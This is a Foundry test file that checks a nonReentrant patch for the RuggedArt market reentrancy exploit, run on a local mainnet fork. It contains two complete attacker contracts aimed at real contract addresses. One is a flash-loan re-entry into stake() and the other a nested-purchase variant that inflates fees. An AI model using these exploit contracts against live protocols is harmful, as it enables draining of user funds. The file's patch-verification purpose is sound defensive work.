// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the RuggedArt / RuggedMarket (Feb 2024) reentrancy.
//
// The fix (patch/fix.diff): both targetedPurchase overloads -- the ETH-paying
// targetedPurchase(uint256[], UniversalRouterExecute) and the RUGGED-paying
// targetedPurchase(uint256[]) -- get the `nonReentrant` modifier that stake(), stakeNFTs(),
// unstake() and claimReward() already carry. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/src/Market.sol) compiled with
// the on-chain implementation's exact compiler settings, immutables carried over; it is built
// by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode. It is etched over the RuggedMarket implementation behind the proxy.
//
// Run: _shared/run_poc.sh 2024-02-RuggedArt_exp --match-path test/RuggedArt_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPool {
    function swap(address, bool, int256, uint160, bytes calldata) external;
    function flash(address, uint256, uint256, bytes calldata) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
    function fee() external view returns (uint24);
}

interface IMarket {
    struct UniversalRouterExecute {
        bytes commands;
        bytes[] inputs;
        uint256 deadline;
    }

    function claimReward() external returns (uint256);
    function targetedPurchase(uint256[] memory _tokenIds, UniversalRouterExecute calldata swapParam) external payable;
    function targetedPurchase(uint256[] memory _tokenIds) external;
    function unstake(uint256 _amount) external;
    function stake(uint256 _amount) external;
    function stakers(address) external view returns (uint256 amountStaked, uint256 rewardDebt);
    function totalStaked() external view returns (uint256);
    function marketFees() external view returns (uint256);
}

interface IRugged is IERC20Like {
    function ownerOf(uint256 id) external view returns (address);
}

IPool constant POOL = IPool(0x99147452078fa5C6642D3E5F7efD51113A9527a5);
IMarket constant MARKET = IMarket(0x2648f5592c09a260C601ACde44e7f8f2944944Fb); // ERC1967 proxy
address constant MARKET_IMPL = 0xFe380fe1DB07e531E3519b9AE3EA9f7888CE20C6; // vulnerable logic
IRugged constant RUGGED = IRugged(0xbE33F57f41a20b2f00DEc91DcC1169597f36221F);
IERC20Like constant WETH = IERC20Like(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
address constant UNIVERSAL_ROUTER = 0x3fC91A3afd70395Cd496C647d5a6CC9D4B2b7FAD;

/// The DeFiHackLabs attack from test/RuggedArt_exp.sol (inline in ContractTest there), moved
/// into its own contract so it can run against both versions. Same constants, same calls.
contract RuggedArtAttacker {
    uint256 constant flashnumber = 22 * 1e18;

    function run() external payable {
        POOL.flash(address(this), flashnumber, 0, abi.encode(0));

        bool zeroForOne = true;
        uint160 sqrtPriceLimitX96 = 4_295_128_740;
        bytes memory data = abi.encodePacked(uint8(0x61));
        int256 amountSpecified = int256(RUGGED.balanceOf(address(this)));
        POOL.swap(address(this), zeroForOne, amountSpecified, sqrtPriceLimitX96, data);
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        MARKET.claimReward();

        uint256[] memory tokenId = new uint256[](20);
        tokenId[0] = 9721;
        tokenId[1] = 5163;
        tokenId[2] = 2347;
        tokenId[3] = 3145;
        tokenId[4] = 2740;
        tokenId[5] = 1878;
        tokenId[6] = 6901;
        tokenId[7] = 3061;
        tokenId[8] = 1922;
        tokenId[9] = 5301;
        tokenId[10] = 454;
        tokenId[11] = 2178;
        tokenId[12] = 8298;
        tokenId[13] = 4825;
        tokenId[14] = 9307;
        tokenId[15] = 2628;
        tokenId[16] = 6115;
        tokenId[17] = 8565;
        tokenId[18] = 7991;
        tokenId[19] = 4945;

        bytes memory commands = new bytes(1);
        commands[0] = 0x04; // SWEEP: sends the 1 wei to this contract -> fallback() re-enters stake()
        bytes[] memory inputs = new bytes[](1);
        inputs[0] = abi.encodePacked(abi.encode(address(0)), abi.encode(address(this)), abi.encode(1));
        IMarket.UniversalRouterExecute memory swapParam =
            IMarket.UniversalRouterExecute({commands: commands, inputs: inputs, deadline: block.timestamp});

        MARKET.targetedPurchase{value: 1}(tokenId, swapParam);
        MARKET.unstake(RUGGED.balanceOf(address(this)));
        RUGGED.transfer(address(POOL), flashnumber + fee0);
    }

    function onERC721Received(address, address, uint256, bytes memory) public pure returns (bytes4) {
        return this.onERC721Received.selector;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) {
            IERC20Like(IPool(msg.sender).token0()).transfer(msg.sender, uint256(amount0Delta));
        } else if (amount1Delta > 0) {
            IERC20Like(IPool(msg.sender).token1()).transfer(msg.sender, uint256(amount1Delta));
        }
    }

    // No receive(): the Universal Router's ETH sweep must land here, as in the original PoC.
    fallback() external payable {
        RUGGED.approve(address(MARKET), type(uint256).max);
        RUGGED.balanceOf(address(this));
        MARKET.stake(flashnumber);
    }
}

/// Variant of the same re-entry: instead of stake(), the Universal Router callback buys NFTs
/// through the RUGGED-paid targetedPurchase() overload. Each nested NFT pays 1.1 RUGGED and
/// takes 1 RUGGED out, so the outer balance-delta check sees +0.1 RUGGED per nested NFT and
/// counts it as the outer payment, while _targetedPurchase books the same 0.1 again as
/// marketFees. With 11 nested NFTs the outer NFT is "paid" by fees that are counted twice.
/// This is why the patch locks BOTH targetedPurchase overloads, not only the ETH one.
contract NestedPurchaseAttacker {
    uint256[] internal outerIds;
    uint256[] internal innerIds;

    function run(uint256[] calldata _outer, uint256[] calldata _inner) external payable {
        outerIds = _outer;
        innerIds = _inner;
        RUGGED.approve(address(MARKET), type(uint256).max);

        bytes memory commands = new bytes(1);
        commands[0] = 0x04; // SWEEP the 1 wei back to this contract -> fallback()
        bytes[] memory inputs = new bytes[](1);
        inputs[0] = abi.encodePacked(abi.encode(address(0)), abi.encode(address(this)), abi.encode(1));
        MARKET.targetedPurchase{value: 1}(
            outerIds, IMarket.UniversalRouterExecute({commands: commands, inputs: inputs, deadline: block.timestamp})
        );
    }

    fallback() external payable {
        MARKET.targetedPurchase(innerIds); // RUGGED-paid overload, re-entered mid-swap
    }
}

contract RuggedArtPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xfe380fe1db07e531e3519b9ae3ea9f7888ce20c6.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_262_234 - 1);
        vm.label(address(MARKET), "RuggedMarket proxy");
        vm.label(MARKET_IMPL, "RuggedMarket impl");
        vm.label(address(RUGGED), "RUGGED");
        vm.label(address(POOL), "RUGGED/WETH pool");
        vm.label(UNIVERSAL_ROUTER, "UniversalRouter");
    }

    function _applyPatch() internal {
        vm.etch(MARKET_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (RuggedArtAttacker attacker) {
        attacker = new RuggedArtAttacker();
        vm.deal(address(this), 1);
    }

    /// Control: on the original code the attack nets ~1.0238 WETH.
    function test_vulnerable_exploitDrainsPool() public {
        RuggedArtAttacker attacker = _newAttacker();
        uint256 poolWethBefore = WETH.balanceOf(address(POOL));
        attacker.run{value: 1}();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH lost", poolWethBefore - WETH.balanceOf(address(POOL)), 18);
        assertGt(profit, 1 ether, "vulnerable market should be exploited");
    }

    /// Same attack against the patched implementation: it reverts and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        RuggedArtAttacker attacker = _newAttacker();
        uint256 poolWethBefore = WETH.balanceOf(address(POOL));
        uint256 poolRuggedBefore = RUGGED.balanceOf(address(POOL));
        uint256 marketRuggedBefore = RUGGED.balanceOf(address(MARKET));
        address nft0Owner = RUGGED.ownerOf(9721);

        // The re-entrant stake() reverts with ReentrancyGuardReentrantCall; the Universal Router's
        // SWEEP (solmate safeTransferETH) reports that as ETH_TRANSFER_FAILED, which bubbles up.
        vm.expectRevert(bytes("ETH_TRANSFER_FAILED"));
        attacker.run{value: 1}();

        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(WETH.balanceOf(address(POOL)), poolWethBefore, "pool keeps its WETH");
        assertEq(RUGGED.balanceOf(address(POOL)), poolRuggedBefore, "pool keeps its RUGGED");
        assertEq(RUGGED.balanceOf(address(MARKET)), marketRuggedBefore, "market keeps its RUGGED");
        assertEq(RUGGED.ownerOf(9721), nft0Owner, "the targeted NFT does not move");
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: market RUGGED (unchanged)", RUGGED.balanceOf(address(MARKET)), 18);
    }

    /// The fix only closes the re-entry: the lock is the one stake() checks.
    function test_patched_reentrantStakeIsTheStepThatFails() public {
        _applyPatch();
        RuggedArtAttacker attacker = _newAttacker();
        uint256 totalStakedBefore = MARKET.totalStaked(); // existing stakers' 511.84 RUGGED
        vm.expectCall(address(MARKET), abi.encodeCall(IMarket.stake, (22 ether)));
        vm.expectRevert(bytes("ETH_TRANSFER_FAILED"));
        attacker.run{value: 1}();
        assertEq(MARKET.totalStaked(), totalStakedBefore, "the re-entrant stake added nothing");
        (uint256 attackerStake,) = MARKET.stakers(address(attacker));
        assertEq(attackerStake, 0, "attacker has no stake");
    }

    /// Honest flow on the patched code: pay ETH, the Universal Router really swaps it for RUGGED
    /// into the market, the buyer receives the NFTs it asked for; staking still works.
    function test_patched_honestEthPurchaseAndStakingStillWork() public {
        _applyPatch();
        uint256[] memory ids = _marketOwnedIds(2);
        address buyer = makeAddr("buyer");
        vm.deal(buyer, 1 ether);

        bytes memory commands = abi.encodePacked(uint8(0x0b), uint8(0x00)); // WRAP_ETH, V3_SWAP_EXACT_IN
        bytes[] memory inputs = new bytes[](2);
        inputs[0] = abi.encode(address(2), uint256(0.5 ether)); // wrap into the router (ADDRESS_THIS)
        bytes memory path = abi.encodePacked(address(WETH), POOL.fee(), address(RUGGED));
        inputs[1] = abi.encode(address(MARKET), uint256(0.5 ether), uint256(2.2 ether), path, false);
        IMarket.UniversalRouterExecute memory swapParam =
            IMarket.UniversalRouterExecute({commands: commands, inputs: inputs, deadline: block.timestamp});

        uint256 marketBefore = RUGGED.balanceOf(address(MARKET));
        uint256 feesBefore = MARKET.marketFees();
        vm.prank(buyer);
        MARKET.targetedPurchase{value: 0.5 ether}(ids, swapParam);

        assertEq(RUGGED.ownerOf(ids[0]), buyer, "buyer owns NFT 0");
        assertEq(RUGGED.ownerOf(ids[1]), buyer, "buyer owns NFT 1");
        assertEq(RUGGED.balanceOf(buyer), 2 ether, "2 NFTs = 2 RUGGED");
        assertEq(MARKET.marketFees(), feesBefore + 0.2 ether, "fee accrued");
        uint256 marketGain = RUGGED.balanceOf(address(MARKET)) - marketBefore;
        emit log_named_decimal_uint("honest: market RUGGED net gain (swap output - 2 NFTs)", marketGain, 18);
        assertGt(marketGain + 2 ether, 2.2 ether, "the swap really paid >= 1.1 RUGGED per NFT");

        // stake / unstake (same lock) still work outside a purchase
        vm.startPrank(buyer);
        RUGGED.approve(address(MARKET), type(uint256).max);
        MARKET.stake(2 ether);
        (uint256 staked,) = MARKET.stakers(buyer);
        assertEq(staked, 2 ether, "staked");
        MARKET.unstake(2 ether);
        (staked,) = MARKET.stakers(buyer);
        assertEq(staked, 0, "unstaked");
        vm.stopPrank();
        assertGe(RUGGED.balanceOf(buyer), 2 ether, "principal returned");
    }

    function _runNested() internal returns (uint256 feesAdded, uint256 marketGain, NestedPurchaseAttacker attacker) {
        uint256[] memory all = _marketOwnedIds(12);
        uint256[] memory outer = new uint256[](1);
        uint256[] memory inner = new uint256[](11);
        outer[0] = all[0];
        for (uint256 i = 0; i < 11; i++) inner[i] = all[i + 1];

        attacker = new NestedPurchaseAttacker();
        vm.prank(address(POOL)); // fund the attacker with the 12.1 RUGGED the 11 nested NFTs cost
        RUGGED.transfer(address(attacker), 12.1 ether);
        vm.deal(address(this), 1);

        uint256 feesBefore = MARKET.marketFees();
        uint256 marketBefore = RUGGED.balanceOf(address(MARKET));
        attacker.run{value: 1}(outer, inner);
        feesAdded = MARKET.marketFees() - feesBefore;
        marketGain = RUGGED.balanceOf(address(MARKET)) - marketBefore;
    }

    /// Control for the variant: on the original code the nested purchase passes; 12 NFTs leave
    /// for 12.1 RUGGED + 1 wei, the market's balance rises 0.1 RUGGED but it books 1.2 RUGGED
    /// of fees for stakers -- 1.1 RUGGED of fees with no tokens behind them.
    function test_vulnerable_nestedRuggedPurchaseInflatesFees() public {
        (uint256 feesAdded, uint256 marketGain, NestedPurchaseAttacker attacker) = _runNested();
        emit log_named_decimal_uint("vulnerable nested: marketFees booked", feesAdded, 18);
        emit log_named_decimal_uint("vulnerable nested: market RUGGED gained", marketGain, 18);
        assertEq(RUGGED.balanceOf(address(attacker)), 12 ether, "attacker holds 12 NFTs");
        assertEq(feesAdded, 1.2 ether, "fees for 12 NFTs");
        assertEq(marketGain, 0.1 ether, "but only 0.1 RUGGED arrived");
    }

    /// Patched: the RUGGED-paid overload shares the lock, so the nested purchase reverts.
    function test_patched_nestedRuggedPurchaseBlocked() public {
        _applyPatch();
        uint256 feesBefore = MARKET.marketFees();
        vm.expectRevert(bytes("ETH_TRANSFER_FAILED"));
        this.runNestedExternal();
        assertEq(MARKET.marketFees(), feesBefore, "no fees booked");
    }

    function runNestedExternal() external {
        _runNested();
    }

    function _marketOwnedIds(uint256 n) internal view returns (uint256[] memory ids) {
        ids = new uint256[](n);
        uint256 found;
        for (uint256 id = 1; id <= 10_000 && found < n; id++) {
            try RUGGED.ownerOf(id) returns (address o) {
                if (o == address(MARKET)) ids[found++] = id;
            } catch {}
        }
        require(found == n, "market owns too few NFTs");
    }
}
